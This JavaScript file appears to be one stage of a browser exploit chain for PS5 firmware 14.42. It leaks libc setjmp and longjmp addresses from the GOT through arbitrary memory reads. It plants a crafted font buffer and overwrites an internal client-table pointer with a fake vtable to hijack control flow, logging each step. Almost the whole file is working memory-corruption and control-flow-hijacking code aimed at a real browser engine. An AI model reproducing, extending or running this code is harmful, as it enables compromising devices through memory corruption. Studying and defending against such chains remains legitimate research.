// Probe v10: K1 trigger steps for PS5 14.42 (relay, setjmp, longjmp, bisect).
// Loaded after k1-locate-v7.js and k1-diag-v8.js (attr probe, sync marks,
// step helpers). Replaces fr_sync_cycle (captures the cycle-5 target FontFace)
// and fr_scan_got (v6 scan, then k1_run_test). Run 9 (v8) stopped after
// MEASURE-K1-DIAG-GOT (stage vtable copy, slot7 = time) and run 10 (v9)
// stopped after K1-SYNC-REACH (stage vtable copy, slot4/slot6 = client ref),
// so v10 uses only the real fake client vtable (fr_fake_client_vt):
//   step 1: relay probe. Callable wrapper W (stage g+0x400) has a stage vtable
//     whose call slot2 is the real client ref (client slot 6). A hit calls
//     ref(rdi=W) and moves the u32 at W+0x10 from 0x21 to 0x22. No libc call.
//   step 2: setjmp capture. Call slot2 = candidate setjmp; the jmp_buf is at W.
//   step 3: longjmp. Call slot2 = candidate longjmp, same kind and same JS
//     helper as step 2, so it returns to the context saved in step 2.
//   fallback (only if step 1 misses): stage vtable bisect 4A..4E.
// Each step has a sync mark before the trigger and a sync mark after it; the
// last K1-SYNC-* or K1-POST-* beacon in the host log names the step that ran.

//#region K1 test
function k1_exec() {
  const vt = fr_vt_num();
  const cand = K1_CANDIDATES[K1_CANDIDATE_INDEX];
  if (!cand) throw new Error('K1_CANDIDATE_INDEX');
  if (!fr_cf || !fr_fake_client_vt || !fr_function_ap) throw new Error('K1_STATE');
  const stageSet = font_sets[1];
  if (!stageSet) throw new Error('K1_STAGE_SET');
  if (!k1_target_face) throw new Error('K1_TARGET_MISS');

  // 1. Candidate GOT slots (libc band), read fresh.
  fr_cache.clear();
  const sjAddr = fr_read_qword(vt + GOT_BASE_DELTA + cand.setjmpSlot, 'K1-GOT-SJ');
  const ljAddr = fr_read_qword(vt + GOT_BASE_DELTA + cand.longjmpSlot, 'K1-GOT-LJ');
  const deltaLJ = ljAddr - sjAddr;
  fr_log(
    'MEASURE-K1-GOT',
    'cand=' + cand.id +
      '|setjmpSlot=0x' + cand.setjmpSlot.toString(16) +
      '|setjmp=' + hex64(sjAddr) +
      '|longjmpSlot=0x' + cand.longjmpSlot.toString(16) +
      '|longjmp=' + hex64(ljAddr) +
      '|delta=' + offhex(deltaLJ) +
      '|lib=' + (fr_is_lib_ptr(sjAddr) && fr_is_lib_ptr(ljAddr) ? 1 : 0) +
      '|cycles=' + fr_stage,
  );
  if (!fr_is_lib_ptr(sjAddr) || !fr_is_lib_ptr(ljAddr) || deltaLJ !== 0x50) throw new Error('K1_GOT_PAIR');

  // 2. Stage buffer (TTF, signature, nonce), stage FontFace, target face.
  const stageRaw = new Uint8Array(K1_STAGE_SIZE);
  const fontBinary = atob(K1_STAGE_FONT_B64);
  if (fontBinary.length === 0 || fontBinary.length > K1_STAGE_SIZE) throw new Error('K1_FIXTURE_LEN_' + fontBinary.length);
  for (let i = 0; i < fontBinary.length; i++) stageRaw[i] = fontBinary.charCodeAt(i) & 255;
  if (stageRaw[0] !== 0 || stageRaw[1] !== 1 || stageRaw[2] !== 0 || stageRaw[3] !== 0) throw new Error('K1_FIXTURE');
  const stageView = new DataView(stageRaw.buffer);
  for (let i = 0; i < K1_SIGNATURE.length; i++) stageView.setUint32(K1_STAGE_K + i * 4, K1_SIGNATURE[i] >>> 0, true);
  const nonce = (((Date.now() ^ Math.floor(Math.random() * 0x7fffffff)) >>> 0) | 1) >>> 0;
  stageView.setUint32(K1_STAGE_NONCE, nonce, true);
  const stageFace = new FontFace('p1245_stage', stageRaw.buffer, { style: 'normal', weight: '400' });
  stageSet.add(stageFace);
  if (stageSet.has(stageFace) !== true) throw new Error('K1_STAGE_SET_ADD');
  const family = 'fr_' + hex32((Date.now() >>> 0) & 0xffffffff);
  fr_cache.clear();
  fr_ctx[0].setLineDash(K1_FAKE_PROPERTIES);
  k1_target_face.family = family;
  if (String(k1_target_face.family) !== family) throw new Error('K1_TARGET_FAMILY');
  stageSet.add(k1_target_face);
  if (stageSet.has(k1_target_face) !== true) throw new Error('K1_TARGET_ADD');

  // 3. Locate the stage backing through the live CF+0x58 client table.
  const stage = k1_locate_stage();
  const seenNonce = rd_u32(fr_read_memory(stage.backing + K1_STAGE_NONCE, 4, 'K1-NONCE'), 0);
  fr_log(
    'MEASURE-K1-LOCATE',
    'table=' + hex64(stage.table) +
      '|set=' + hex64(stage.set) +
      '|face=' + hex64(stage.face) +
      '|backing=' + hex64(stage.backing) +
      '|vecSize=' + stage.vecSize +
      '|nonce=' + (seenNonce === nonce ? 1 : 0) +
      '|cycles=' + fr_stage,
  );
  if (seenNonce !== nonce) throw new Error('K1_NONCE');
  if (stageSet.delete(k1_target_face) !== true || stageSet.has(k1_target_face) !== false) throw new Error('K1_TARGET_DETACH');

  // 3b. Attribute probe (CF+0x58 is still the real table here).
  k1_attr_probe(k1_target_face);

  // 4. Fake graph at CF+0x58. The callable wrapper W and its stage vtable are
  // in the stage buffer (k1-diag-v8.js).
  const backing = stage.backing;
  const graphBase = backing + K1_STAGE_GRAPH;
  const graphPtr = graphBase + 0x3c;
  const clientsOrig = fr_read_memory(fr_cf + 0x58, 16, 'K1-CF-ORIG');
  const tableOrig = rd_u64(clientsOrig, 0);
  const opOrig = rd_u32(clientsOrig, 8);
  const maxOrig = rd_u32(clientsOrig, 12);
  if (opOrig > maxOrig) throw new Error('K1_CF_COUNTS');
  let wired = false;
  let relayOk = 0;
  let sjOk = 0;
  let sjRip = 0;
  let sjRsp = 0;
  let sjCw = 0;
  let sjMx = 0;
  let ljTried = 0;
  const restore = () => {
    fr_sync_write_pointer(fr_cf + 0x58, tableOrig, 'K1-CF-RESTORE');
    fr_sync_write_pair(fr_cf + 0x60, opOrig, maxOrig, 'K1-CF-RESTORE-COUNTS');
    fr_cache.clear();
    const back = fr_read_memory(fr_cf + 0x58, 16, 'K1-CF-RESTORED');
    const bt = rd_u64(back, 0);
    const bo = rd_u32(back, 8);
    const bm = rd_u32(back, 12);
    fr_log(
      'MEASURE-K1-RESTORE',
      'table=' + hex64(bt) +
        '|expect=' + hex64(tableOrig) +
        '|op=' + bo +
        '|max=' + bm +
        '|ok=' + (bt === tableOrig && bo === opOrig && bm === maxOrig ? 1 : 0) +
        '|cycles=' + fr_stage,
    );
  };

  try {
    fr_sync_write_pointer(fr_cf + 0x58, graphPtr, 'K1-CF-CLIENTS');
    fr_sync_write_pair(fr_cf + 0x60, opOrig, maxOrig, 'K1-CF-COUNTS');
    wired = true;
    // Self-test: P45 pair write into the stage buffer, read via stage_view.
    fr_sync_write_pair(backing + K1_STAGE_GRAPH + 0x100, 0x3b, 0x123, 'K1-WTEST');
    const wtestFrom = stageView.getUint32(K1_STAGE_GRAPH + 0x100, true);
    const wtestTo = stageView.getUint32(K1_STAGE_GRAPH + 0x104, true);
    fr_cache.clear();
    const clientsNow = fr_read_memory(fr_cf + 0x58, 16, 'K1-CF-VERIFY');
    const tableNow = rd_u64(clientsNow, 0);
    const opNow = rd_u32(clientsNow, 8);
    const maxNow = rd_u32(clientsNow, 12);
    fr_log(
      'MEASURE-K1-WIRE',
      'cf=' + hex64(fr_cf) +
        '|graph=' + hex64(graphBase) +
        '|graphPtr=' + hex64(graphPtr) +
        '|origTable=' + hex64(tableOrig) +
        '|table=' + hex64(tableNow) +
        '|op=' + opNow +
        '|max=' + maxNow +
        '|origOp=' + opOrig +
        '|origMax=' + maxOrig +
        '|wtest=' + hex32(wtestFrom) + ',' + hex32(wtestTo) +
        '|cycles=' + fr_stage,
    );
    if (wtestFrom !== 0x3b || wtestTo !== 0x123) throw new Error('K1_WTEST');
    if (tableNow !== graphPtr || opNow !== opOrig || maxNow !== maxOrig) throw new Error('K1_WIRING');

    // 5. Steps (k1-diag-v8.js). W = backing + K1_STAGE_GRAPH + 0x400.
    const diag = k1_diag_make({ stageView, stageRaw, backing, vt, cf: fr_cf });

    // Step 1: relay probe with the real fake client vtable (kind sa: 100% -> 111%).
    const r1 = diag.relayRef('sa');
    relayOk = r1.ok ? 1 : 0;
    if (relayOk) {
      // Step 2: setjmp capture through the callable (kind display: auto -> swap).
      const r2 = diag.setjmpTest('display', sjAddr);
      sjOk = r2.ok ? 1 : 0;
      sjRip = r2.rip;
      sjRsp = r2.rsp;
      sjCw = r2.cw;
      sjMx = r2.mx;
      if (sjOk) {
        // Step 3: longjmp through the callable (kind display: swap -> block).
        diag.longjmpTest('display', ljAddr);
        ljTried = 1;
      } else {
        fr_log('MEASURE-K1-SKIP', 'longjmp=1|reason=setjmp_not_ok|cycles=' + fr_stage);
      }
    } else {
      // Fallback: stage vtable bisect (no libc call).
      diag.probeVt('display', '4A', 0, 0, 0);
      diag.probeVt('display', '4B', 0, 0, diag.clientDeref);
      diag.probeVt('ur', '4C', diag.clientRef, 0, 0);
      diag.probeVt('sa', '4D', 0, diag.clientRef, 0);
      diag.probeVt('display', '4E', diag.clientRef, diag.clientRef, 0);
    }
  } finally {
    if (wired) {
      try {
        restore();
      } catch (e) {
        fr_log('MEASURE-K1-RESTORE-ERR', String((e && e.message) || e).slice(0, 120));
      }
    }
  }
  k1_result =
    'cand=' + cand.id +
    '|relayOk=' + relayOk +
    '|sjAddr=' + hex64(sjAddr) +
    '|ljAddr=' + hex64(ljAddr) +
    '|sjOk=' + sjOk +
    '|rip=' + hex64(sjRip) +
    '|rsp=' + hex64(sjRsp) +
    '|cw=0x' + hex32(sjCw) +
    '|mx=0x' + hex32(sjMx) +
    '|ljTried=' + ljTried +
    '|cycles=' + fr_stage;
}

function k1_run_test() {
  try {
    k1_exec();
    fr_log('MEASURE-K1-RESULT', k1_result);
  } catch (e) {
    fr_log('MEASURE-K1-ABORT', String((e && e.message) || e).slice(0, 160));
    throw e;
  }
}
//#endregion

//#region overrides
// Capture the cycle-5 FontFace; keeps the v5 cycle body.
function fr_sync_cycle(d) {
  if (fr_stage + 1 > FR_MAX_CYCLES) throw new Error('FR_CYCLE_LIMIT');
  fr_stage++;
  const s = fr_stage;
  fr_plan[s] = d;
  const ur = 'U+' + d.from.toString(16).toUpperCase() + '-' + d.to.toString(16).toUpperCase();
  const face = new FontFace('FR' + s, 'local(serif)', { unicodeRange: ur });
  if (s === 5) k1_target_face = face;
  face.loaded;
  document.fonts.add(face);
  try {
    fr_ctx[s - 1].font = '10px FR' + s;
    fr_ctx[s - 1].measureText(String.fromCharCode(d.from));
  } catch (e) {
    fr_log('S' + s + '-X', e.name);
  }
  return s;
}

// Save v6 fr_scan_got and assign (not declare) fr_scan_got to avoid hoisting.
const fr_k1_v6_scan = fr_scan_got;
fr_scan_got = function () {
  fr_k1_v6_scan();
  k1_run_test();
};
//#endregion
